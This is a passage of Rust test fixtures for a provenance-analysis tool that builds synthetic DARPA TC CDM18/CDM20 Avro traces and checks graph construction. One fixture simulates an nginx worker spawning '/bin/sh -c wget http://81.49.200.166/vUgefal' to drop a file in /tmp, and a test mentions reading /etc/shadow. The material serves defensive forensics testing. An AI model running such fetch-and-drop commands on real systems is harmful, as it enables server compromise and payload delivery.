        event_record(92, "EVENT_READ", 1, 77, 1200, None),
    ];
    write_trace(dir, "malformed-cdm.bin", &records)
}

/// The real `TCCDMDatum` envelope, as `docs/TCCDMDatum.avsc` defines it: a
/// record named `TCCDMDatum` in the CDM18 namespace, whose `datum` field is a
/// sixteen-branch union, beside `CDMVersion` and `source`. Every other fixture
/// here encodes the inner datum alone, which is not what a real file contains.
///
/// The branch records are reduced to the fields this adapter reads, but the
/// sixteen names and their order are exactly `aetia_cadets::DATUM_BRANCHES`,
/// pinned by `the_envelope_schema_matches_the_adapters_branch_order`: a decoded
/// union carries only its index, so a reordered branch list would mis-identify
/// every record type while still parsing. The E3 schema itself is third-party
/// material the repository deliberately does not vendor, so this is written out
/// rather than loaded from `docs/`.
const ENVELOPE_SCHEMA_JSON: &str = r#"{
  "type": "record", "name": "TCCDMDatum", "namespace": "com.bbn.tc.schema.avro.cdm18",
  "fields": [
    {"name": "datum", "type": [
      {"type": "record", "name": "Host", "fields": []},
      {"type": "record", "name": "Principal", "fields": [
        {"name": "uuid", "type": {"type": "fixed", "name": "UUID", "size": 16}},
        {"name": "userId", "type": "string"},
        {"name": "username", "type": ["null", "string"]}]},
      {"type": "record", "name": "ProvenanceTagNode", "fields": []},
      {"type": "record", "name": "Subject", "fields": [
        {"name": "uuid", "type": "UUID"},
        {"name": "type", "type": {"type": "enum", "name": "SubjectType",
          "symbols": ["SUBJECT_PROCESS", "SUBJECT_THREAD", "SUBJECT_UNIT", "SUBJECT_BASIC_BLOCK"]}},
        {"name": "cid", "type": "int"},
        {"name": "startTimestampNanos", "type": "long"},
        {"name": "cmdLine", "type": ["null", "string"]}]},
      {"type": "record", "name": "FileObject", "fields": [{"name": "uuid", "type": "UUID"}]},
      {"type": "record", "name": "UnnamedPipeObject", "fields": [{"name": "uuid", "type": "UUID"}]},
      {"type": "record", "name": "RegistryKeyObject", "fields": []},
      {"type": "record", "name": "PacketSocketObject", "fields": []},
      {"type": "record", "name": "NetFlowObject", "fields": [
        {"name": "uuid", "type": "UUID"},
        {"name": "localAddress", "type": "string"},
        {"name": "localPort", "type": "int"},
        {"name": "remoteAddress", "type": "string"},
        {"name": "remotePort", "type": "int"}]},
      {"type": "record", "name": "MemoryObject", "fields": []},
      {"type": "record", "name": "SrcSinkObject", "fields": []},
      {"type": "record", "name": "Event", "fields": [
        {"name": "uuid", "type": "UUID"},
        {"name": "type", "type": {"type": "enum", "name": "EventType",
          "symbols": ["EVENT_FORK", "EVENT_OPEN", "EVENT_READ", "EVENT_RECVFROM", "EVENT_WRITE", "EVENT_CREATE_OBJECT"]}},
        {"name": "subject", "type": ["null", "UUID"]},
        {"name": "predicateObject", "type": ["null", "UUID"]},
        {"name": "predicateObjectPath", "type": ["null", "string"]},
        {"name": "timestampNanos", "type": "long"}]},
      {"type": "record", "name": "UnitDependency", "fields": []},
      {"type": "record", "name": "TimeMarker", "fields": []},
      {"type": "record", "name": "StartMarker", "fields": []},
      {"type": "record", "name": "EndMarker", "fields": []}
    ]},
    {"name": "CDMVersion", "type": "string"},
    {"name": "source", "type": {"type": "enum", "name": "InstrumentationSource",
      "symbols": ["SOURCE_ANDROID_JAVA_CLEARSCOPE", "SOURCE_ANDROID_NATIVE_CLEARSCOPE",
                  "SOURCE_FREEBSD_OPENBSM_TRACE", "SOURCE_FREEBSD_DTRACE_CADETS"]}}
  ]
}"#;

fn envelope_schema() -> apache_avro::Schema {
    apache_avro::Schema::parse_str(ENVELOPE_SCHEMA_JSON).expect("envelope schema")
}

/// An enum value carrying the index its schema gives the symbol. A symbol that
/// is not in the list is a fixture bug, not a test case.
fn sym(symbols: &[&str], name: &str) -> Value {
    let i = symbols.iter().position(|s| *s == name).expect("symbol");
    Value::Enum(i as u32, name.to_string())
}

const EVENT_TYPES: [&str; 6] = [
    "EVENT_FORK",
    "EVENT_OPEN",
    "EVENT_READ",
    "EVENT_RECVFROM",
    "EVENT_WRITE",
    "EVENT_CREATE_OBJECT",
];

/// One `TCCDMDatum`. Fields are given in schema order, and `datum` carries the
/// branch's index in `DATUM_BRANCHES`, which is how a reader names it.
pub(crate) fn envelope(type_name: &str, fields: Vec<(&str, Value)>) -> Value {
    let index = aetia_cadets::DATUM_BRANCHES
        .iter()
        .position(|b| *b == type_name)
        .expect("a CDM18 datum branch");
    let branch = Value::Record(
        fields
            .into_iter()
            .map(|(k, v)| (k.to_string(), v))
            .collect(),
    );
    Value::Record(vec![
        (
            "datum".to_string(),
            Value::Union(index as u32, Box::new(branch)),
        ),
        ("CDMVersion".to_string(), Value::String("18".to_string())),
        (
            "source".to_string(),
            sym(
                &[
                    "SOURCE_ANDROID_JAVA_CLEARSCOPE",
                    "SOURCE_ANDROID_NATIVE_CLEARSCOPE",
                    "SOURCE_FREEBSD_OPENBSM_TRACE",
                    "SOURCE_FREEBSD_DTRACE_CADETS",
                ],
                "SOURCE_FREEBSD_DTRACE_CADETS",
            ),
        ),
    ])
}

fn opt(v: Option<Value>) -> Value {
    match v {
        Some(v) => Value::Union(1, Box::new(v)),
        None => Value::Union(0, Box::new(Value::Null)),
    }
}

pub(crate) fn envelope_process(n: u128, pid: i32, start: i64, cmdline: &str) -> Value {
    envelope(
        "Subject",
        vec![
            ("uuid", uuid128(n)),
            (
                "type",
                sym(
                    &[
                        "SUBJECT_PROCESS",
                        "SUBJECT_THREAD",
                        "SUBJECT_UNIT",
                        "SUBJECT_BASIC_BLOCK",
                    ],
                    "SUBJECT_PROCESS",
                ),
            ),
            ("cid", Value::Int(pid)),
            ("startTimestampNanos", Value::Long(start)),
            ("cmdLine", opt(Some(Value::String(cmdline.to_string())))),
        ],
    )
}

pub(crate) fn envelope_event(
    n: u128,
    ty: &str,
    subject: u128,
    object: u128,
    ts: i64,
    path: Option<&str>,
) -> Value {
    envelope(
        "Event",
        vec![
            ("uuid", uuid128(n)),
            ("type", sym(&EVENT_TYPES, ty)),
            ("subject", opt(Some(uuid128(subject)))),
            ("predicateObject", opt(Some(uuid128(object)))),
            (
                "predicateObjectPath",
                opt(path.map(|p| Value::String(p.to_string()))),
            ),
            ("timestampNanos", Value::Long(ts)),
        ],
    )
}

/// The worked example again — the same five-node chain as `wget_drop_trace` —
/// but encoded through the real `TCCDMDatum` envelope instead of a bare datum.
/// This is the only fixture whose bytes have the shape a CADETS E3 file has,
/// so it is what keeps the adapter able to read one.
pub fn envelope_trace(dir: &std::path::Path) -> std::io::Result<std::path::PathBuf> {
    let records = vec![
        envelope(
            "NetFlowObject",
            vec![
                ("uuid", cdm_uuid(1)),
                ("localAddress", Value::String("10.0.0.5".into())),
                ("localPort", Value::Int(44321)),
                ("remoteAddress", Value::String("81.49.200.166".into())),
                ("remotePort", Value::Int(80)),
            ],
        ),
        envelope_process(2, 4721, 100, "nginx: worker process"),
        envelope_process(3, 4988, 150, "/bin/sh -c wget http://81.49.200.166/vUgefal"),
        envelope_process(4, 4991, 200, "wget http://81.49.200.166/vUgefal"),
        envelope("FileObject", vec![("uuid", cdm_uuid(5))]),
        envelope_event(90, "EVENT_RECVFROM", 2, 1, 1000, None),
        envelope_event(91, "EVENT_FORK", 2, 3, 2000, None),
        envelope_event(92, "EVENT_FORK", 3, 4, 3000, None),
        envelope_event(93, "EVENT_WRITE", 4, 5, 4000, Some("/tmp/vUgefal")),
    ];
    std::fs::create_dir_all(dir)?;
    let path = dir.join("wget-drop-envelope.bin");
    aetia_cadets::write_ocf(&path, &records, &envelope_schema())
        .map_err(|e| std::io::Error::other(e.to_string()))?;
    Ok(path)
}

/// A `why` whose ancestor chain runs into a DAMAGED record: an `EVENT_WRITE`
/// into the pipe whose subject UUID no record in the file defines.
///
/// The drop class matters. A write IS a flow this model represents, so this
/// drop genuinely lost a causal edge: the pipe lost its only inbound edge and
/// the process that filled it cannot be placed on any node. The pipe is the
/// walk's last node, and `why(/tmp/payload)` must report it as a severed
/// frontier rather than call it a root. A GAP drop — a bookkeeping event, or a
/// pipe *creation*, which carries nothing the fork edge does not already give —
/// would prove nothing here, because it loses no edge and marks nothing.
///
/// The dropped event comes FIRST in the file, before any edge has created its
/// endpoints, which is what a real time-ordered trace does. The builder defers
/// such an attribution to freeze. `severed_frontier_trace_drop_last` is the
/// same trace with the drop at the end; both orders must give the same answer.
pub fn severed_frontier_trace(dir: &std::path::Path) -> std::io::Result<std::path::PathBuf> {
    severed_frontier_envelope(dir, "severed-frontier-envelope.bin", true)
}

/// `severed_frontier_trace` with the dropped event last in the file.
pub fn severed_frontier_trace_drop_last(
    dir: &std::path::Path,
) -> std::io::Result<std::path::PathBuf> {
    severed_frontier_envelope(dir, "severed-frontier-drop-last-envelope.bin", false)
}

fn severed_frontier_envelope(
    dir: &std::path::Path,
    name: &str,
    drop_first: bool,
) -> std::io::Result<std::path::PathBuf> {
    // Entity 77 is defined by no record at all: that is the damage. Its half of
    // the attribution lands on no node and is counted unattributable.
    let dropped = envelope_event(90, "EVENT_WRITE", 77, 2, 1000, None);
    let mut records = vec![
        envelope("UnnamedPipeObject", vec![("uuid", cdm_uuid(2))]),
        envelope("FileObject", vec![("uuid", cdm_uuid(3))]),
        envelope_process(4, 200, 20, "payload-writer"),
    ];
    let events = [
        envelope_event(91, "EVENT_READ", 4, 2, 2000, None),
        envelope_event(92, "EVENT_WRITE", 4, 3, 3000, Some("/tmp/payload")),
    ];
    if drop_first {
        records.push(dropped);
        records.extend(events);
    } else {
        records.extend(events);
        records.push(dropped);
    }
    write_envelope(dir, name, &records)
}

/// Two processes talking through a pipe, ending in a file. It also carries one
/// dropped write into the pipe from a subject no record defines, attributed to
/// the pipe, which the walk passes through on its way to the writer: an
/// interior drop, so the answer stays complete.
///
/// The drop is a DAMAGE class for the same reason the severed-frontier fixture
/// uses one: a drop that loses no edge attributes nothing, and the pipe would
/// carry no mark at all, leaving this test vacuous.
pub fn pipe_flow_trace(dir: &std::path::Path) -> std::io::Result<std::path::PathBuf> {
    let records = vec![
        envelope_process(1, 100, 10, "writer"),
        envelope("UnnamedPipeObject", vec![("uuid", cdm_uuid(2))]),
        envelope_process(3, 200, 20, "reader"),
        envelope("FileObject", vec![("uuid", cdm_uuid(4))]),
        envelope_event(91, "EVENT_WRITE", 1, 2, 1000, None),
        envelope_event(92, "EVENT_READ", 3, 2, 2000, None),
        envelope_event(93, "EVENT_WRITE", 3, 4, 3000, Some("/tmp/out")),
        envelope_event(90, "EVENT_WRITE", 77, 2, 500, None),
    ];
    write_envelope(dir, "pipe-flow-envelope.bin", &records)
}

pub(crate) fn write_envelope(
    dir: &std::path::Path,
    name: &str,
    records: &[Value],
) -> std::io::Result<std::path::PathBuf> {
    std::fs::create_dir_all(dir)?;
    let path = dir.join(name);
    aetia_cadets::write_ocf(&path, records, &envelope_schema())
        .map_err(|e| std::io::Error::other(e.to_string()))?;
    Ok(path)
}

/// A reduced but STRUCTURALLY REAL CDM20 envelope: a record with a sixteen
/// branch union, a CDMVersion and a RecordType, in the cdm20 namespace.
///
/// Reduced in its field sets, not in its shape. `cdm_schema` is a map-of-map,
/// which makes a datum resolve by its key and never exercises the union index;
/// this schema produces a genuine `Value::Union`, which is what an E5
/// container holds and what the index table is for.
///
/// The branch order and the symbols are the adapter's own tables, so this
/// schema agrees with them by construction. It proves that the index reaches
/// the lookup, not that the tables are right; the tables are pinned where they
/// are defined, against a hand copy of the real schema's order.
pub fn cdm20_union_schema() -> apache_avro::Schema {
    let branches: Vec<String> = aetia_cadets::DATUM_BRANCHES_V20
        .iter()
        .map(|b| {
            format!(
                r#"{{"type":"record","name":"{b}","fields":[
                     {{"name":"uuid","type":["null",{{"type":"fixed","name":"UUID_{b}","size":16}}],"default":null}},
                     {{"name":"type","type":["null","string"],"default":null}},
                     {{"name":"predicateObjectPath","type":["null","string"],"default":null}},
                     {{"name":"subject","type":["null",{{"type":"fixed","name":"Subject_{b}","size":16}}],"default":null}},
                     {{"name":"predicateObject","type":["null",{{"type":"fixed","name":"Object_{b}","size":16}}],"default":null}},
                     {{"name":"predicateObject2","type":["null",{{"type":"fixed","name":"Object2_{b}","size":16}}],"default":null}},
                     {{"name":"predicateObject2Path","type":["null","string"],"default":null}},
                     {{"name":"timestampNanos","type":["null","long"],"default":null}},
                     {{"name":"cid","type":["null","long"],"default":null}},
                     {{"name":"uuid1","type":["null",{{"type":"fixed","name":"End1_{b}","size":16}}],"default":null}},
                     {{"name":"uuid2","type":["null",{{"type":"fixed","name":"End2_{b}","size":16}}],"default":null}},
                     {{"name":"properties","type":["null",{{"type":"map","values":"string"}}],"default":null}},
                     {{"name":"name","type":["null","string"],"default":null}},
                     {{"name":"names","type":["null",{{"type":"array","items":"string"}}],"default":null}},
                     {{"name":"cmdLine","type":["null","string"],"default":null}},
                     {{"name":"hostName","type":["null","string"],"default":null}},
                     {{"name":"localPrincipal","type":["null",{{"type":"fixed","name":"Principal_{b}","size":16}}],"default":null}},
                     {{"name":"userId","type":["null","string"],"default":null}},
                     {{"name":"startTimestampNanos","type":["null","long"],"default":null}}
                   ]}}"#
            )
        })
        .collect();
    let record_types: Vec<String> = aetia_cadets::RECORD_TYPES_V20
        .iter()
        .map(|s| format!("\"{s}\""))
        .collect();
    let schema = format!(
        r#"{{"type":"record","name":"TCCDMDatum","namespace":"com.bbn.tc.schema.avro.cdm20",
            "fields":[
              {{"name":"datum","type":[{}]}},
              {{"name":"CDMVersion","type":"string"}},
              {{"name":"type","type":{{"type":"enum","name":"RecordType","symbols":[{}]}}}},
              {{"name":"hostId","type":["null",{{"type":"fixed","name":"HostId","size":16}}],"default":null}}
            ]}}"#,
        branches.join(","),
        record_types.join(",")
    );
    apache_avro::Schema::parse_str(&schema).expect("cdm20 fixture schema")
}

/// The fields every branch of `cdm20_union_schema` declares, in its order.
const CDM20_FIELDS: [&str; 19] = [
    "uuid",
    "type",
    "predicateObjectPath",
    "subject",
    "predicateObject",
    "predicateObject2",
    "predicateObject2Path",
    "timestampNanos",
    "cid",
    "uuid1",
    "uuid2",
    "properties",
    "name",
    "names",
    "cmdLine",
    "hostName",
    // A subject names the principal it runs under, and a principal its ids.
    "localPrincipal",
    "userId",
    "startTimestampNanos",
];

/// A record on union branch `index`, carrying `fields` and null in every other
/// one. The RecordType comes from the same index, so a well-formed fixture is
/// well-formed by construction and a disagreement has to be written on purpose.
///
/// It names no host. `cdm20_on_host` gives it one.
pub fn cdm20_envelope(index: u32, fields: Vec<(&str, Value)>) -> Value {
    let mut given: std::collections::HashMap<&str, Value> = fields.into_iter().collect();
    let record = CDM20_FIELDS
        .iter()
        .map(|name| {
            let value = match given.remove(name) {
                Some(v) => Value::Union(1, Box::new(v)),
                None => Value::Union(0, Box::new(Value::Null)),
            };
            (name.to_string(), value)
        })
        .collect();
    // A misspelt name would otherwise be dropped and read as a null.
    assert!(given.is_empty(), "no such field: {:?}", given.keys());
    let symbol = aetia_cadets::RECORD_TYPES_V20[index as usize];
    Value::Record(vec![
        (
            "datum".to_string(),
            Value::Union(index, Box::new(Value::Record(record))),
        ),
        (
            "CDMVersion".to_string(),
            Value::String(aetia_cadets::CDM20_VERSION.to_string()),
        ),
        ("type".to_string(), Value::Enum(index, symbol.to_string())),
        ("hostId".to_string(), Value::Union(0, Box::new(Value::Null))),
    ])
}

/// A `cdm20_envelope` record as collected on `host`.
pub fn cdm20_on_host(host: u8, envelope: Value) -> Value {
    let Value::Record(mut fields) = envelope else {
        unreachable!("cdm20_envelope returns a record");
    };
    for (name, value) in &mut fields {
        if name == "hostId" {
            *value = Value::Union(1, Box::new(cdm_uuid(host)));
        }
    }
    Value::Record(fields)
}

/// A CDM20 trace whose process both writes to a named pipe and splices from
/// it. The write is a modelled flow and gives both entities a node; the splice
/// is a flow this model has no edge for, so what it does to those nodes is the
/// whole question. `EVENT_SPLICE` is CDM20-only, which is why there is no
/// CDM18 counterpart to this fixture.
pub fn cdm20_splice_trace(dir: &std::path::Path) -> std::io::Result<std::path::PathBuf> {
    const SUBJECT: u32 = 4;
    const IPC_OBJECT: u32 = 6;
    const EVENT: u32 = 12;
    let text = |s: &str| Value::String(s.to_string());
    let records = vec![
        cdm20_envelope(
            SUBJECT,
            vec![
                ("uuid", cdm_uuid(1)),
                ("type", text("SUBJECT_PROCESS")),
                ("cid", Value::Long(100)),
            ],
        ),
        cdm20_envelope(
            IPC_OBJECT,
            vec![
                ("uuid", cdm_uuid(2)),
                ("type", text("IPC_OBJECT_PIPE_NAMED")),
            ],
        ),
        cdm20_envelope(
            EVENT,
            vec![
                ("uuid", cdm_uuid(3)),
                ("type", text("EVENT_WRITE")),
                ("subject", cdm_uuid(1)),
                ("predicateObject", cdm_uuid(2)),
                ("timestampNanos", Value::Long(1_000)),
            ],
        ),
        cdm20_envelope(
            EVENT,
            vec![
                ("uuid", cdm_uuid(4)),
                ("type", text("EVENT_SPLICE")),
                ("subject", cdm_uuid(1)),
                ("predicateObject", cdm_uuid(2)),
                ("timestampNanos", Value::Long(2_000)),
            ],
        ),
    ];
    let p = dir.join("cdm20-splice.avro");
    aetia_cadets::write_ocf(&p, &records, &cdm20_union_schema())
        .map_err(|e| std::io::Error::other(e.to_string()))?;
    Ok(p)
}

/// A record on union branch `index` whose `RecordType` declares `declared`
/// instead. `cdm20_envelope` takes both names from one index, so this has to be
/// written on purpose; nothing in a well-formed fixture produces it.
fn cdm20_envelope_declaring(index: u32, declared: u32, fields: Vec<(&str, Value)>) -> Value {
    let Value::Record(mut r) = cdm20_envelope(index, fields) else {
        unreachable!("cdm20_envelope returns a record");
    };
    let symbol = aetia_cadets::RECORD_TYPES_V20[declared as usize];
    let mut replaced = 0;
    for (k, v) in r.iter_mut() {
        if k == "type" {
            *v = Value::Enum(declared, symbol.to_string());
            replaced += 1;
        }
    }
    assert_eq!(replaced, 1, "one RecordType to replace");
    Value::Record(r)
}

/// A CDM20 trace of two records on branch 9, `NetFlowObject`: one that agrees
/// with itself, and one whose `RecordType` says `Event` instead. The second is
/// the contradiction `branch_disagreement` refuses, and neither of its two
/// names is believed. The first is there so a build over this trace reports a
/// contradiction beside something it did read, rather than an empty graph.
pub fn cdm20_contradicting_trace(dir: &std::path::Path) -> std::io::Result<std::path::PathBuf> {
    const NETFLOW: u32 = 9;
    const EVENT: u32 = 12;
    let records = vec![
        cdm20_envelope(NETFLOW, vec![("uuid", cdm_uuid(1))]),
        cdm20_envelope_declaring(NETFLOW, EVENT, vec![("uuid", cdm_uuid(2))]),
    ];
    let p = dir.join("cdm20-contradiction.avro");
    aetia_cadets::write_ocf(&p, &records, &cdm20_union_schema())
        .map_err(|e| std::io::Error::other(e.to_string()))?;
    Ok(p)
}

/// One record on branch index 11, which is `SrcSinkObject` under CDM20 and
/// `Event` under CDM18. Reading it as the latter is the exact failure the
/// version gate prevents, so this is the minimal trace that detects it.
pub fn cdm20_minimal_trace(dir: &std::path::Path) -> std::io::Result<std::path::PathBuf> {
    let p = dir.join("cdm20-minimal.avro");
    let schema = cdm20_union_schema();
    let mut w = apache_avro::Writer::new(&schema, std::fs::File::create(&p)?).expect("writer");
    w.append_value(cdm20_envelope(11, vec![])).expect("append");
    w.flush().expect("flush");
    Ok(p)
}

/// A CDM20 container whose record declares `version` as its `CDMVersion`.
///
/// With any `version` other than `CDM20_VERSION` this is the exact
/// self-contradiction the version latch exists to catch: the container's own
/// schema says one release, the record inside says another, and the branch
/// table that named the record may therefore be the wrong one. Branch index 11
/// is `SrcSinkObject` under CDM20 and `Event` under CDM18, so reading this
/// under the wrong table is silently wrong rather than an error.
pub fn cdm20_trace_declaring_version(
    dir: &std::path::Path,
    version: &str,
) -> std::io::Result<std::path::PathBuf> {
    let p = dir.join(format!("cdm20-declaring-{version}.avro"));
    let schema = cdm20_union_schema();
    let mut w = apache_avro::Writer::new(&schema, std::fs::File::create(&p)?).expect("writer");
    let Value::Record(mut fields) = cdm20_envelope(11, vec![]) else {
        unreachable!("cdm20_envelope returns a record");
    };
    let mut replaced = 0;
    for (k, v) in fields.iter_mut() {
        if k == "CDMVersion" {
            *v = Value::String(version.to_string());
            replaced += 1;
        }
    }
    assert_eq!(
        replaced, 1,
        "the envelope must carry exactly one CDMVersion"
    );
    w.append_value(Value::Record(fields)).expect("append");
    w.flush().expect("flush");
    Ok(p)
}

/// One `IpcObject` of each of the nine `IpcObjectType` subtypes (ordinals 0-8),
/// then a process (9) and its write to the pathname socket (10). `IpcObject`
/// has no path field, and the adapter attaches an event's
/// `predicateObjectPath` to a `File` only, so the path that event carries gives
/// the socket no name.
///
/// The subtypes are in the schema's order with uuids 1 to 9, the process is 10
/// and the event 11, so the socket the event names is uuid 5.
pub fn cdm20_ipc_trace(dir: &std::path::Path) -> std::io::Result<std::path::PathBuf> {
    // Branch indices, spelt as numbers: looking them up by name in the
    // adapter's table would let a wrong table move the fixture with it.
    const SUBJECT: u32 = 4;
    const IPC_OBJECT: u32 = 6;
    const EVENT: u32 = 12;
    let text = |s: &str| Value::String(s.to_string());

    let mut records: Vec<Value> = [
        "IPC_OBJECT_PIPE_NAMED",
        "IPC_OBJECT_PIPE_UNNAMED",
        "IPC_OBJECT_SOCKET_ABSTRACT",
        "IPC_OBJECT_SOCKET_PAIR",
        "IPC_OBJECT_SOCKET_PATHNAME",
        "IPC_OBJECT_SOCKET_UNNAMED",
        "IPC_OBJECT_WINDOWS_ALPC",
        "IPC_OBJECT_WINDOWS_MAILSLOT",
        "IPC_OBJECT_SOCKET_NETLINK",
    ]
    .iter()
    .zip(1u8..)
    .map(|(subtype, n)| {
        cdm20_envelope(
            IPC_OBJECT,
            vec![("uuid", cdm_uuid(n)), ("type", text(subtype))],
        )
    })
    .collect();
    records.push(cdm20_envelope(
        SUBJECT,
        vec![
            ("uuid", cdm_uuid(10)),
            ("type", text("SUBJECT_PROCESS")),
            ("cid", Value::Long(100)),
        ],
    ));
    records.push(cdm20_envelope(
        EVENT,
        vec![
            ("uuid", cdm_uuid(11)),
            ("type", text("EVENT_WRITE")),
            ("subject", cdm_uuid(10)),
            ("predicateObject", cdm_uuid(5)),
            ("predicateObjectPath", text("/var/run/app.sock")),
            ("timestampNanos", Value::Long(1_000)),
        ],
    ));

    let p = dir.join("cdm20-ipc.avro");
    aetia_cadets::write_ocf(&p, &records, &cdm20_union_schema())
        .map_err(|e| std::io::Error::other(e.to_string()))?;
    Ok(p)
}

#[cfg(test)]
mod tests {
    use super::*;
    use aetia_model::{EdgeKind, EntityId, NodeKind};

    #[test]
    fn wget_drop_is_the_five_node_chain_from_the_spec() {
        let g = wget_drop();
        assert_eq!(g.counts().nodes, 5, "endpoint, nginx, sh, wget, file");
        assert_eq!(g.counts().edges, 4);

        let file = g.node_by_entity(EntityId(DROPPED)).expect("dropped file");
        assert_eq!(g.node(file).kind(), NodeKind::File);
        assert_eq!(g.node(file).path(), Some("/tmp/vUgefal"));

        let net = g.node_by_entity(EntityId(NET)).expect("endpoint");
        assert_eq!(g.node(net).kind(), NodeKind::NetworkEndpoint);
        assert_eq!(
            g.incoming(net, aetia_model::Timestamp(i64::MAX)).count(),
            0,
            "the entry point has no incoming edge, so it is a structural root"
        );
    }

    /// The decisive fixture. A time-blind traversal returns `/etc/shadow` as
    /// an ancestor of the written file; a time-respecting one does not.
    #[test]
    fn false_dependency_reads_the_secret_after_the_write() {
        let g = false_dependency();
        let shadow = g.node_by_entity(EntityId(SHADOW)).expect("shadow");
        let dropped = g.node_by_entity(EntityId(DROPPED)).expect("dropped");

        let write_ts = g.node(dropped).last_ts();
        let read_ts = g.node(shadow).first_ts();
        assert!(
            read_ts > write_ts,
            "the secret must be read strictly after the write, or the fixture proves nothing"
        );
    }

    /// The second decisive fixture. Under a severance-blind traversal the pipe
    /// comes back as a root and the answer as complete, so the mark has to be
    /// on the pipe and on nothing else.
    #[test]
    fn severed_frontier_marks_the_pipe_that_lost_its_inbound_edge() {
        let g = severed_frontier();
        let pipe = g.node_by_entity(EntityId(PIPE)).expect("pipe");
        assert!(g.node(pipe).severed_inbound());
        assert!(!g.node(pipe).severed_outbound());
        assert_eq!(
            g.node(pipe).severance_reason(),
            Some("EVENT_WRITE whose subject was never defined"),
            "the reason is what tells an operator damage from an expected gap"
        );
        assert_eq!(
            g.incoming(pipe, aetia_model::Timestamp(i64::MAX)).count(),
            0,
            "the lost edge is the only one that would have come in"
        );
        for other in [WGET, DROPPED] {
            let n = g.node_by_entity(EntityId(other)).expect("node");
            assert!(!g.node(n).severed_inbound() && !g.node(n).severed_outbound());
        }
    }

    #[test]
    fn recreated_path_maps_one_path_to_two_nodes() {
        let g = recreated_path();
        assert_eq!(g.nodes_by_path("/tmp/vUgefal").len(), 2);
    }

    #[test]
    fn read_storm_keeps_every_duplicate_edge() {
        let g = read_storm();
        assert_eq!(g.counts().nodes, 2);
        assert_eq!(g.counts().edges, 40_000);
        assert_eq!(g.report().duplicate_edges, 39_999);
    }

    #[test]
    fn cycle_has_mutual_influence_between_a_process_and_a_file() {
        let g = cycle();
        assert_eq!(g.counts().nodes, 2);
        assert_eq!(g.counts().edges, 4, "write, read, write, read");
    }

    #[test]
    fn multi_root_has_two_independent_entry_points() {
        let g = multi_root();
        let roots: Vec<_> = (0..g.counts().nodes as u32)
            .map(aetia_model::NodeId)
            .filter(|n| g.incoming(*n, aetia_model::Timestamp(i64::MAX)).count() == 0)
            .collect();
        assert_eq!(roots.len(), 2);
    }

    #[test]
    fn all_scenarios_are_named_and_distinct() {
        let names: Vec<&str> = all().iter().map(|(n, _)| *n).collect();
        assert_eq!(
            names,
            vec![
                "wget-drop",
                "false-dependency",
                "recreated-path",
                "read-storm",
                "cycle",
                "multi-root",
                "severed-frontier",
                "two-hosts",
                "renamed"
            ]
        );
    }

    #[test]
    fn every_scenario_survives_a_snapshot_round_trip() {
        let dir = std::env::temp_dir().join("aetia-fixtures-roundtrip");
        std::fs::create_dir_all(&dir).unwrap();
        write_all(&dir).expect("write");
        for (name, built) in all() {
            let opened = aetia_graph::Graph::open(&dir.join(format!("{name}.aetia")))
                .unwrap_or_else(|e| panic!("{name}: {e}"));
            assert_eq!(opened.counts(), built.counts(), "{name}");
        }
    }

    #[test]
    fn edge_kinds_used_by_wget_drop_are_the_spec_chain() {
        let g = wget_drop();
        let mut kinds: Vec<EdgeKind> = (0..g.counts().edges as u32)
            .map(|i| g.edge(aetia_model::EdgeId(i)).kind())
            .collect();
        kinds.sort_unstable();
        let mut want = vec![
            EdgeKind::Recv,
            EdgeKind::Spawn,
            EdgeKind::Spawn,
            EdgeKind::Write,
        ];
        want.sort_unstable();
        assert_eq!(kinds, want);
    }

    /// `variant` names a datum branch by its index, so the fixture schema's
    /// union must list the sixteen branches in the adapter's order exactly. A
    /// transposition here would parse and then mis-identify every record.
    #[test]
    fn the_envelope_schema_matches_the_adapters_branch_order() {
        let schema = envelope_schema();
        let apache_avro::Schema::Record(record) = &schema else {
            panic!("the envelope is a record: {schema:?}");
        };
        assert_eq!(record.name.name(), "TCCDMDatum");
        assert_eq!(record.name.namespace(), Some(aetia_cadets::CDM18_NAMESPACE));
        let datum = record
            .fields
            .iter()
            .find(|f| f.name == "datum")
            .expect("a datum field");
        let apache_avro::Schema::Union(union) = &datum.schema else {
            panic!("datum is a union: {:?}", datum.schema);
        };
        let names: Vec<&str> = union
            .variants()
            .iter()
            .map(|v| match v {
                apache_avro::Schema::Record(r) => r.name.name(),
                other => panic!("every branch is a record: {other:?}"),
            })
            .collect();
        assert_eq!(names, aetia_cadets::DATUM_BRANCHES);
    }

    /// The reduced envelope above is written from `docs/TCCDMDatum.avsc`, which
    /// is third-party material the repository fetches rather than vendors. When
    /// that file is present this checks the reduction against it, so a branch
    /// order or a field shape that drifts from BBN's own schema fails here
    /// instead of surviving to the manual E3 run. Without the file there is
    /// nothing to compare, and the test says so rather than passing silently.
    #[test]
    fn the_reduced_envelope_agrees_with_the_real_schema_when_it_is_present() {
        let real_path = std::path::Path::new("../../docs/TCCDMDatum.avsc");
        let Ok(text) = std::fs::read_to_string(real_path) else {
            eprintln!(
                "skipped: {} is absent; fetch it to check the reduction against BBN's schema",
                real_path.display()
            );
            return;
        };
        let real = apache_avro::Schema::parse_str(&text).expect("the real schema parses");
        let (real_branches, ours) = (datum_branches(&real), datum_branches(&envelope_schema()));

        let real_names: Vec<&str> = real_branches.iter().map(name_of).collect();
        assert_eq!(
            real_names,
            aetia_cadets::DATUM_BRANCHES,
            "the adapter's branch order no longer matches BBN's"
        );

        // Every field the reduction declares must exist in the real branch with
        // the same nullability. A field we treat as always present that is in
        // fact optional reads a null as damage; the reverse drops a value.
        for (theirs, mine) in real_branches.iter().zip(ours.iter()) {
            for f in fields_of(mine) {
                let real_field = fields_of(theirs)
                    .into_iter()
                    .find(|r| r.name == f.name)
                    .unwrap_or_else(|| {
                        panic!("{}.{} is not in the real schema", name_of(mine), f.name)
                    });
                assert_eq!(
                    nullable(&f.schema),
                    nullable(&real_field.schema),
                    "{}.{} differs in nullability from the real schema",
                    name_of(mine),
                    f.name
                );
            }
        }
    }

    fn datum_branches(schema: &apache_avro::Schema) -> Vec<apache_avro::Schema> {
        let apache_avro::Schema::Record(record) = schema else {
            panic!("the envelope is a record");
        };
        let datum = record
            .fields
            .iter()
            .find(|f| f.name == "datum")
            .expect("a datum field");
        let apache_avro::Schema::Union(union) = &datum.schema else {
            panic!("datum is a union");
        };
        union.variants().to_vec()
    }

    fn name_of(schema: &apache_avro::Schema) -> &str {
        match schema {
            apache_avro::Schema::Record(r) => r.name.name(),
            other => panic!("every branch is a record: {other:?}"),
        }
    }

    fn fields_of(schema: &apache_avro::Schema) -> Vec<apache_avro::schema::RecordField> {
        match schema {
            apache_avro::Schema::Record(r) => r.fields.clone(),
            other => panic!("every branch is a record: {other:?}"),
        }
    }

